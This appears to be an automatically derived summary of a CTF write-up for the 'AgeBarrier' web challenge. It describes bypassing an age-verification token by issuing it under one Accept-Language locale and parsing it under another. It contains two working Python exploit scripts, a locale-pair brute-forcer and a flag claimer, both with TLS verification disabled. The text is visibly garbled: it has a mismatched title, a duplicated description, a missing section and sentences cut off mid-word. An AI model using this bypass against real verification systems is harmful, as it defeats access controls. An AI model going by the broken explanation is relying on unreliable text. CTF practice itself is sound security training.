# Hey there!

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-07AFC4F72D33A66A`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: writeups/web/agebarrier/lil-l3ak/agebarrier.md
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/writeups/web/agebarrier/lil-l3ak/agebarrier.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

Name: AgeBarrier Difficulty: Medium Author: Abyss Description: The youngsters are easily bypassing age verification systems nowadays, so I made my very own bleeding-edge and future-proof age verification system. Surely, it's impenetrable?

## Concept

Name: AgeBarrier Difficulty: Medium Author: Abyss Description: The youngsters are easily bypassing age verification systems nowadays, so I made my very own bleeding-edge and future-proof age verification system. Surely, it's impenetrable?

## Objective

Reproduce the documented solution for Hey there! and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Part 1: Analyzing the Backend Logic
- Part 3: The Breakthrough - Finding the Golden Pair
- Part 4: The Final Script

## Tools

python

## Phases

### analysis: Part 1: Analyzing the Backend Logic

The first step was to understand the application's core. The source code revealed a fairly standard webapp with a few key components responsible for the age verification flow. Key Files: ProductController.kt: Handles the API endpoints for listing and claiming products. DefaultVerificationTokenService.kt: Manages the creation and validation of JWT tokens used for verification. DefaultDateTimeFormatterProviderService.kt: Provides a date formatter based on the user's locale. The vulnerability is in

```kotlin
@Service
class DefaultDateTimeFormatterProviderService : DateTimeFormatterProviderService {
    override fun get(): DateTimeFormatter {
        return DateTimeFormatter.ofLocalizedDate(FormatStyle.SHORT)
            .withLocale(LocaleContextHolder.getLocale())
            .withResolverStyle(ResolverStyle.LENIENT)
    }
}
```

**Expected:** revealed a fairly standard webapp with a few key components responsible for the age verification flow.

### analysis: Part 3: The Breakthrough - Finding the Golden Pair

After several failed attempts, a systematic, brute-force approach was the only logical next step. By scripting the process of requesting a token with one locale and immediately trying to use it with another, we managed to get a working locale pair. A working combination was finally discovered: en-US and ja-JP. Here is why this seemingly random pair works perfectly: 1. Token Issuing (Accept-Language: en-US): The server uses the American SHORT date format, which is M/d/yy. For the date of the chal

```py
import requests
import sys
import json
import itertools

# Disable warnings for unverified HTTPS requests, common in challenge environments
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

LOCALES = ["en-US", "en-GB", "en-CA", "en-AU", "fr-FR", "fr-CA", "de-DE", "de-AT", "es-ES", "es-MX", "it-IT", "nl-NL", "pt-PT", "pt-BR", "sv-SE", "da-DK", "fi-FI", "is-IS", "no-NO", "pl-PL", "ru-RU", "ja-JP", "ko-KR", "zh-CN", "zh-TW", "ar-SA", "fa-IR", "hi-IN", "tr-TR", "el-GR", "cs-CZ", "hu-HU"]
def solve_challenge(base_url):
    token_url = f"{base_url}/tokens"
    product_url = f"{base_url}/products/3"
    print(f"[*] Target: {base_url}")
    print(f"[*] Beginning locale pair testing. This may take a few minutes...")
    # Create all possible pairs of locales (issuing_locale, parsing_locale)
    locale_pairs = list(itertools.product(LOCALES, repeat=2))
    total_pairs = len(locale_pairs)

    for i, (issuing_locale, parsing_locale) in enumerate(locale_pairs):
        # We don't need to test a locale against itself
        if issuing_locale == parsing_locale:
            continue

        progress_bar = f"[{i+1}/{total_pairs}]"
        print(f"\r{progress_bar} Testing pair: Issuer '{issuing_locale}', Parser '{parsing_locale}'...", end="", flush=True)
        
        try:
            with requests.Session() as session:
                token_headers = {'Accept-Language': issuing_locale}
                token_response = session.post(token_url, headers=token_headers, timeout=5, verify=False)
                if token_response.status_code != 200:
                    continue  
                verification_token = token_response.json().get('token')
                if not verification_token:
                    continue 
                # Step 2: Claim the product with the parsing locale
                claim_headers = {'Content-Type': 'application/json', 'Accept-Language': parsing_locale}
                claim_body = {'token': verification_token}
                claim_response = session.post(product_url, headers=claim_headers, json=claim_body, timeout=5, verify=False)

                # Check for success (200 OK)
                if claim_response.status_code == 200:
                    print(f"\n[+] Found a working locale combination: Issuer='{issuing_locale}', Parser='{parsing_locale}'")
                

        except (requests.exceptions.RequestException, json.JSONDecodeError):
            # Ignore any network or JSON errors and move to the next pair
            continue
    
    print("\n\n[!] Exhausted all locale pairs in the list without success.")

if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage: python solve.py ")
        sys.exit(1)
    
    target_host = sys.argv[1]
    solve_challenge(target_host)
```

**Expected:** C:\Users\Lenovo\Downloads\private_website\dist>python3 meow.py https://1c29aad8-5acb-40b7-8f3b-8c540de33f55.chall.nnsc.tf/
[*] Target: https://1c29aad8-5acb-40b7-8f3b-8c540de33f55.chall.nnsc.tf/
[*] Beginning locale pair testing. This may take a few minutes...
[22/1024] Testing pair: Issuer 'en-US', Parser 'ja-JP'...
[+] Found a working locale combination: Issuer='en-US', Parser='ja-JP'

### analysis: Part 4: The Final Script

This final script removes the bruteforcing part and claims the flag.

```python
import requests
import sys
import json

# Disable warnings for unverified HTTPS requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

def solve_challenge(host, port):
    base_url = f"https://{host}"
    token_url = f"{base_url}/tokens"
    product_url = f"{base_url}/products/3"

    print(f"[*] Target: {base_url}")

    with requests.Session() as session:
        # --- Step 1: Obtain a token with 'en-US' locale (M/d/yy format) ---
        print("[*] Step 1: Requesting a token with 'Accept-Language: en-US'...")
        token_headers = {'Accept-Language': 'en-US'}
        response = session.post(token_url, headers=token_headers, timeout=10, verify=False)
        response.raise_for_status()
        verification_token = response.json().get('token')
        print(f"[+] Successfully retrieved token.")

        # --- Step 2: Claim the flag with 'ja-JP' locale (expects y/M/d format) ---
        print("\n[*] Step 2: Claiming the flag with the token and 'Accept-Language: ja-JP'...")
        claim_headers = {
            'Content-Type': 'application/json',
            'Accept-Language': 'ja-JP'
        }
        claim_body = {'token': verification_token}
        response = session.post(product_url, headers=claim_headers, json=claim_body, timeout=10, verify=False)
        response.raise_for_status()
        flag = response.json().get('content')

        print("\n" + "="*40)
        print(f"  [SUCCESS] Flag retrieved!")
        print(f"  {flag}")
        print("="*40)

if __name__ == "__main__":
    solve_challenge("2848d092-2713-4d86-8665-7423ee31d19d.chall.nnsc.tf", "443")
```

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `writeups/web/agebarrier/lil-l3ak/agebarrier.md`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/writeups/web/agebarrier/lil-l3ak/agebarrier.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
